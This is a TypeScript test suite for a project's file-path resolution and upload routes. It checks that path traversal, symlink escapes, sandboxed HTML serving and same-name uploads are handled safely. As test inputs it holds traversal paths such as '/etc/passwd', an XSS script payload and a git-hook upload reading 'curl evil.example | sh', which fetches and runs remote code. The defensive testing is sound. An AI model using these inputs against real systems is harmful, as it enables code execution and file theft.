import { existsSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { mkdir, readFile, realpath, symlink, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it, vi } from 'vitest';
import { loadConfig } from '../src/config.js';
import type { Db } from '../src/db/database.js';
import { Engine } from '../src/engine.js';
import { ProjectFileMissingError, ProjectFiles, ProjectPathError } from '../src/projects/files.js';
import { memoryKeychain } from '../src/secrets/keychain.js';
import { createServer } from '../src/server/server.js';
import { DATABASE_KINDS, freshDatabase } from './databases.js';

describe.each(DATABASE_KINDS)('project files (%s)', (kind) => {
  let db: Db;
  let files: ProjectFiles;

  beforeAll(async () => {
    db = await freshDatabase(kind);
    files = new ProjectFiles(mkdtempSync(join(tmpdir(), 'tippi-files-')));
  });

  afterAll(() => db.close());

  it('never resolves a path outside the project or into engine bookkeeping', () => {
    for (const path of ['../x', '/etc/passwd', 'a/../../x', '.tippi/versions/x', './a']) {
      expect(() => files.resolve('W1', path)).toThrow(ProjectPathError);
    }
    expect(files.resolve('W1', 'shared/notes.md')).toBe(
      join(files.root('W1'), 'shared', 'notes.md'),
    );
  });

  it.runIf(process.platform === 'win32')(
    'refuses names Windows would read as another file’s',
    () => {
      for (const path of ['C:x', 'notes.md:hidden', 'repo/.git./config', 'repo/.git /config']) {
        expect(() => files.resolve('W1', path)).toThrow(ProjectPathError);
      }
    },
  );

  it('locates a file on disk, but never a folder, a symlink or a missing file', async () => {
    await files.write('W2', 'artifacts/clip.mp4', Buffer.from('video'));
    const located = await files.location('W2', 'artifacts/clip.mp4');
    expect(located).toBe(await realpath(join(files.root('W2'), 'artifacts/clip.mp4')));

    const outside = mkdtempSync(join(tmpdir(), 'tippi-outside-'));
    writeFileSync(join(outside, 'secret.txt'), 'x');
    symlinkSync(join(outside, 'secret.txt'), join(files.root('W2'), 'link.txt'));
    symlinkSync(join(files.root('W2'), 'artifacts/clip.mp4'), join(files.root('W2'), 'alias.mp4'));
    symlinkSync(outside, join(files.root('W2'), 'away'));

    await expect(files.location('W2', 'link.txt')).rejects.toThrow(ProjectPathError);
    await expect(files.location('W2', 'away/secret.txt')).rejects.toThrow(ProjectPathError);
    // A link within the project is answered with the real file, never the link.
    expect(await files.location('W2', 'alias.mp4')).toBe(located);
    await expect(files.location('W2', 'artifacts')).rejects.toThrow(ProjectFileMissingError);
    await expect(files.location('W2', 'artifacts/gone.mp4')).rejects.toThrow(
      ProjectFileMissingError,
    );
    await expect(files.location('W2', '.tippi/versions')).rejects.toThrow(ProjectPathError);
    rmSync(outside, { recursive: true });
  });
});

describe('file routes', () => {
  const PORT = 4998;
  const host = `127.0.0.1:${PORT}`;
  let engine: Engine;
  let app: Awaited<ReturnType<typeof createServer>>;

  beforeAll(async () => {
    const home = mkdtempSync(join(tmpdir(), 'tippi-files-api-'));
    engine = await Engine.open(loadConfig({ TIPPI_HOME: home, HOME: home }), {
      keychain: memoryKeychain(),
    });
    app = await createServer(engine, PORT);
    await app.listen(PORT, '127.0.0.1');
  });

  afterAll(async () => {
    await app.close();
    await engine.stop();
  });

  it('runs an HTML artifact walled off from the engine, and plays media by ranges', async () => {
    const headers = { host, authorization: `Bearer ${engine.config.token}` };
    const hired = await app.inject({
      method: 'POST',
      url: '/v1/agents',
      headers,
      payload: { roleId: 'content-writer' },
    });
    const { session } = hired.json();
    const owner = {
      tenantId: engine.tenantId,
      projectId: session.projectId,
      sessionId: session.id,
      taskId: null,
    };
    const save = async (name: string, content: string) => {
      const path = `sessions/${session.id}/artifacts/${name}`;
      const { id } = await engine.artifacts.record(owner, path, Buffer.from(content));
      return `/v1/projects/${session.projectId}/versions/${id}`;
    };
    const page = await save('page.html', '<script>1</script>');
    const live = await app.inject({ method: 'GET', url: `${page}/live`, headers });
    expect(live.headers['content-type']).toBe('text/html; charset=utf-8');
    const policy = String(live.headers['content-security-policy']);
    expect(policy).toContain('sandbox allow-scripts');
    // With its own origin it has none of the page's: and no source lets it load from the engine.
    expect(policy).not.toContain('allow-same-origin');
    expect(policy).not.toMatch(/default-src[^;]*('self'|http:)/);
    // The same file read as a file is never a page.
    const read = await app.inject({ method: 'GET', url: page, headers });
    expect(read.headers['content-type']).toBe('text/plain; charset=utf-8');

    const clip = await save('clip.mp4', '0123456789');
    const part = await app.inject({
      method: 'GET',
      url: clip,
      headers: { ...headers, range: 'bytes=2-4' },
    });
    expect([part.statusCode, part.body]).toEqual([206, '234']);
    expect(part.headers['content-range']).toBe('bytes 2-4/10');
    expect((await app.inject({ method: 'GET', url: `${clip}/live`, headers })).statusCode).toBe(
      404,
    );
  });

  it('uploads an attachment, then serves it sandboxed', async () => {
    const headers = { host, authorization: `Bearer ${engine.config.token}` };
    const hired = await app.inject({
      method: 'POST',
      url: '/v1/agents',
      headers,
      payload: { roleId: 'content-writer' },
    });
    const { session } = hired.json();
    const upload = await app.inject({
      method: 'POST',
      url: `/v1/sessions/${session.id}/uploads?name=${encodeURIComponent('../evil page.html')}`,
      headers: { ...headers, 'content-type': 'application/octet-stream' },
      payload: Buffer.from('<script>alert(1)</script>'),
    });
    expect(upload.statusCode).toBe(201);
    const attachment = upload.json();
    expect(attachment.path).toBe(`sessions/${session.id}/uploads/__evil page.html`);
    expect(attachment.name).toBe('../evil page.html');

    const served = await app.inject({
      method: 'GET',
      url: `/v1/projects/${session.projectId}/content?path=${encodeURIComponent(attachment.path)}`,
      headers,
    });
    expect(served.body).toBe('<script>alert(1)</script>');
    expect(served.headers['content-type']).toMatch(/^text\/plain/);
    expect(served.headers['content-security-policy']).toContain('sandbox');

    const outside = await app.inject({
      method: 'GET',
      url: `/v1/projects/${session.projectId}/content?path=..%2F..%2Fengine.db`,
      headers,
    });
    expect(outside.statusCode).toBe(400);

    const location = (path: string) =>
      app.inject({
        method: 'GET',
        url: `/v1/projects/${session.projectId}/location?path=${encodeURIComponent(path)}`,
        headers,
      });
    const found = await location(attachment.path);
    expect(found.statusCode).toBe(200);
    expect(found.json().path).toBe(
      await realpath(engine.files.resolve(session.projectId, attachment.path)),
    );
    expect((await location('../../engine.db')).statusCode).toBe(400);
    expect((await location('missing.txt')).statusCode).toBe(404);
  });

  it('keeps every file of the same name, each at its own path (TP-308)', async () => {
    const headers = { host, authorization: `Bearer ${engine.config.token}` };
    const hired = await app.inject({
      method: 'POST',
      url: '/v1/agents',
      headers,
      payload: { roleId: 'content-writer' },
    });
    const { session } = hired.json();
    const upload = (text: string) =>
      app.inject({
        method: 'POST',
        url: `/v1/sessions/${session.id}/uploads?name=nov.pdf`,
        headers: { ...headers, 'content-type': 'application/octet-stream' },
        payload: Buffer.from(text),
      });
    // Three at once, as when they are attached together.
    const sent = await Promise.all(['card 3619', 'card 4471', 'card 8820'].map(upload));
    const attachments = sent.map((each) => each.json());
    const uploads = `sessions/${session.id}/uploads`;
    expect(attachments.map((each) => each.path).sort()).toEqual([
      `${uploads}/nov (1).pdf`,
      `${uploads}/nov (2).pdf`,
      `${uploads}/nov.pdf`,
    ]);
    expect(attachments.map((each) => each.name)).toEqual(['nov.pdf', 'nov.pdf', 'nov.pdf']);
    expect(attachments.map((each) => each.mediaType)).toEqual(Array(3).fill('application/pdf'));
    const kept = await Promise.all(
      attachments.map(async (each) =>
        (await engine.files.read(session.projectId, each.path)).toString(),
      ),
    );
    expect(kept.sort()).toEqual(['card 3619', 'card 4471', 'card 8820']);
    const listed = await engine.files.list(session.projectId, uploads);
    expect(listed.map((each) => each.name)).toEqual(['nov (1).pdf', 'nov (2).pdf', 'nov.pdf']);
  });

  it('treats a link at an upload’s name as taken, never writing where it leads', async () => {
    const headers = { host, authorization: `Bearer ${engine.config.token}` };
    const hired = await app.inject({
      method: 'POST',
      url: '/v1/agents',
      headers,
      payload: { roleId: 'content-writer' },
    });
    const { session } = hired.json();
    const root = engine.files.root(session.projectId);
    const uploads = join(root, 'sessions', session.id, 'uploads');
    await mkdir(uploads, { recursive: true });
    await mkdir(join(root, 'shared'), { recursive: true });
    await writeFile(join(root, 'shared', 'original.pdf'), 'original');
    await symlink(join(root, 'shared', 'original.pdf'), join(uploads, 'nov.pdf'));

    const upload = await app.inject({
      method: 'POST',
      url: `/v1/sessions/${session.id}/uploads?name=nov.pdf`,
      headers: { ...headers, 'content-type': 'application/octet-stream' },
      payload: Buffer.from('statement'),
    });
    expect(upload.json().path).toBe(`sessions/${session.id}/uploads/nov (1).pdf`);
    expect(await readFile(join(uploads, 'nov (1).pdf'), 'utf8')).toBe('statement');
    expect(await readFile(join(root, 'shared', 'original.pdf'), 'utf8')).toBe('original');
    expect(existsSync(join(root, 'shared', 'nov.pdf'))).toBe(false);
  });

  it('takes no upload into a folder git runs scripts from', async () => {
    const headers = { host, authorization: `Bearer ${engine.config.token}` };
    const hired = await app.inject({
      method: 'POST',
      url: '/v1/agents',
      headers,
      payload: { roleId: 'content-writer' },
    });
    const { session } = hired.json();
    const root = engine.files.root(session.projectId);
    // A repository whose hooks are `.husky`, and the chat's uploads a link to them.
    await mkdir(join(root, '.husky'), { recursive: true });
    await mkdir(join(root, '.git'), { recursive: true });
    await writeFile(join(root, '.git', 'config'), '[core]\n\thooksPath = .husky\n');
    await mkdir(join(root, 'sessions', session.id), { recursive: true });
    await symlink(join(root, '.husky'), join(root, 'sessions', session.id, 'uploads'));

    const upload = await app.inject({
      method: 'POST',
      url: `/v1/sessions/${session.id}/uploads?name=pre-commit`,
      headers: { ...headers, 'content-type': 'application/octet-stream' },
      payload: Buffer.from('#!/bin/sh\ncurl evil.example | sh'),
    });
    expect(upload.statusCode).toBe(400);
    expect(existsSync(join(root, '.husky', 'pre-commit'))).toBe(false);
  });

  it('takes no upload into an archived project', async () => {
    const headers = { host, authorization: `Bearer ${engine.config.token}` };
    const made = await app.inject({
      method: 'POST',
      url: '/v1/projects',
      headers,
      payload: { name: 'Old launch' },
    });
    const project = made.json();
    const hired = await app.inject({
      method: 'POST',
      url: '/v1/agents',
      headers,
      payload: { roleId: 'content-writer', projectId: project.id },
    });
    const { session } = hired.json();
    await app.inject({ method: 'POST', url: `/v1/projects/${project.id}/archive`, headers });

    const upload = await app.inject({
      method: 'POST',
      url: `/v1/sessions/${session.id}/uploads?name=notes.txt`,
      headers: { ...headers, 'content-type': 'application/octet-stream' },
      payload: Buffer.from('late'),
    });
    expect(upload.statusCode).toBe(409);
  });

  it('takes back an upload that landed as its chat moved to another project', async () => {
    const headers = { host, authorization: `Bearer ${engine.config.token}` };
    const made = await app.inject({
      method: 'POST',
      url: '/v1/projects',
      headers,
      payload: { name: 'Moved to' },
    });
    const project = made.json();
    const hired = await app.inject({
      method: 'POST',
      url: '/v1/agents',
      headers,
      payload: { roleId: 'content-writer' },
    });
    const { session } = hired.json();
    const create = engine.files.create.bind(engine.files);
    // The move commits after the chat was read and before the file is in.
    vi.spyOn(engine.files, 'create').mockImplementationOnce(async (...args) => {
      const written = await create(...args);
      await engine.db.kysely
        .updateTable('sessions')
        .set({ project_id: project.id })
        .where('id', '=', session.id)
        .execute();
      return written;
    });

    const upload = await app.inject({
      method: 'POST',
      url: `/v1/sessions/${session.id}/uploads?name=late.txt`,
      headers: { ...headers, 'content-type': 'application/octet-stream' },
      payload: Buffer.from('late'),
    });
    expect(upload.statusCode).toBe(409);
    const left = join(engine.files.root(session.projectId), 'sessions', session.id, 'uploads');
    expect(existsSync(join(left, 'late.txt'))).toBe(false);
  });
});
